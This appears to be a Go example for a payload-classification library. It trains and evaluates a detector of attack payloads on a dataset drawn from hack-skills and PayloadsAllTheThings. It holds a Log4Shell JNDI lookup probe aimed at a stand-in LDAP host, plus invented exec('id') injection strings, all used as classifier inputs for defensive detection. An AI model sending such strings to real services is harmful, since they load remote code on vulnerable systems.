// Example 02 loads the curated real-world payload dataset extracted from
// yaklang/hack-skills and PayloadsAllTheThings, trains a 128d Matryoshka secvec.Model,
// evaluates on the unseen Holdout split, demonstrates Downgrade(64d)/Upgrade(256d),
// performs zero-retrain incremental prototype learning, and exports/reloads .svmodel.
package main

import (
	"bufio"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"

	"github.com/yaklang/secvec"
)

type payloadRecord struct {
	ID             string `json:"id"`
	Label          string `json:"label"`
	Split          string `json:"split"`
	IsHardNegative bool   `json:"is_hard_negative"`
	Source         string `json:"source"`
	Payload        string `json:"payload"`
}

func locateDataset(rel string) string {
	for _, cand := range []string{
		filepath.Join("examples", "datasets", rel),
		filepath.Join("datasets", rel),
		filepath.Join("..", "datasets", rel),
	} {
		if _, err := os.Stat(cand); err == nil {
			return cand
		}
	}
	return filepath.Join("examples", "datasets", rel)
}

func main() {
	dataPath := locateDataset("payloads_hackskills_patt.jsonl")
	f, err := os.Open(dataPath)
	if err != nil {
		panic(err)
	}
	defer f.Close()

	var trainSamples, holdoutSamples []secvec.Sample
	sc := bufio.NewScanner(f)
	for sc.Scan() {
		line := sc.Bytes()
		if len(line) == 0 {
			continue
		}
		var rec payloadRecord
		if err := json.Unmarshal(line, &rec); err != nil {
			panic(err)
		}
		s := secvec.NewPayloadSample2x(rec.Label, rec.Payload, rec.IsHardNegative)
		if rec.Split == "holdout" {
			holdoutSamples = append(holdoutSamples, s)
		} else {
			trainSamples = append(trainSamples, s)
		}
	}
	if err := sc.Err(); err != nil {
		panic(err)
	}

	fmt.Printf("Loaded %s -> Train=%d, Holdout=%d\n\n", dataPath, len(trainSamples), len(holdoutSamples))

	// 1. 从零训练 128d 套娃分类器
	cfg := secvec.DefaultTrainConfig(secvec.SpacePayload)
	cfg.InputDim = secvec.DimPVec2x
	cfg.HiddenDim = 64
	cfg.Epochs = 90
	cfg.HardNegBoost = 2.5
	customModel, err := secvec.Train(trainSamples, cfg)
	if err != nil {
		panic(err)
	}

	rep := secvec.Evaluate(customModel, holdoutSamples)
	fmt.Print(rep.FormatTable("Custom Trained 128d Model on hack-skills + PayloadsAllTheThings Holdout"))

	// 2. 同时用内置预训练模型直接评测同一批真实 Holdout 样本
	prebuilt, err := secvec.DefaultPayloadModel()
	if err != nil {
		panic(err)
	}
	repPrebuilt := secvec.Evaluate(prebuilt, holdoutSamples)
	fmt.Print("\n" + repPrebuilt.FormatTable("Prebuilt DefaultPayloadModel (128d) on Same Real-World Holdout"))

	// 3. 模型套娃降级 (128d -> 64d) 与升级 (128d -> 256d)
	down64, err := customModel.Downgrade(secvec.DimPVec)
	if err != nil {
		panic(err)
	}
	up256, err := customModel.Upgrade(secvec.DimPVec4x)
	if err != nil {
		panic(err)
	}
	probe := "${${lower:j}ndi:${lower:l}dap://198.51.100.8:1389/Exploit}"
	p64 := down64.Predict(secvec.EmbedPayloadString(probe))
	p256 := up256.Predict4x(secvec.EmbedPayload4xString(probe))
	fmt.Printf("\n=== 模型动态升降级跨档互操作 ===\n")
	fmt.Printf("  Downgrade(64d)  判别 Log4Shell -> %s (conf=%.3f, CWE=%s)\n", p64.Label, p64.Confidence, p64.Meta.CWE)
	fmt.Printf("  Upgrade(256d)   判别 Log4Shell -> %s (conf=%.3f, ATT&CK=%s)\n", p256.Label, p256.Confidence, p256.Meta.AttackID)

	// 4. 免重训在线增量学习新型专属攻击家族 + 二进制导出校验
	newZeroDay := secvec.EmbedPayload2xString("X-Custom-Exploit::@@GHOST_BITS_CAST_RCE_V2@@::exec('id')")
	customMeta := secvec.ClassMeta{
		Name:        "AtkCustomGhostBits",
		Category:    "attack",
		IsAttack:    true,
		Severity:    4,
		CWE:         "CWE-94",
		AttackID:    "T1190",
		Description: "自定义 GhostBits 编码截断绕过利用家族",
	}
	if err := customModel.LearnIncrementalSlice(customMeta, [][]float32{newZeroDay[:]}, 2); err != nil {
		panic(err)
	}

	blob, err := customModel.MarshalBinary()
	if err != nil {
		panic(err)
	}
	reloaded, err := secvec.DecodeModel(blob)
	if err != nil {
		panic(err)
	}
	variantHit := reloaded.Predict2x(secvec.EmbedPayload2xString("X-Custom-Exploit::@@GHOST_BITS_CAST_RCE_V2@@::exec('whoami')"))
	fmt.Printf("\n=== 在线增量学习 + .svmodel v2 导出重载验证 (%d bytes) ===\n", len(blob))
	fmt.Printf("  变种载荷命中 -> %s (%s) | conf=%.3f | proto_sim=%.3f\n",
		variantHit.Label, variantHit.Meta.Description, variantHit.Confidence, variantHit.ProtoSimilarity)
}
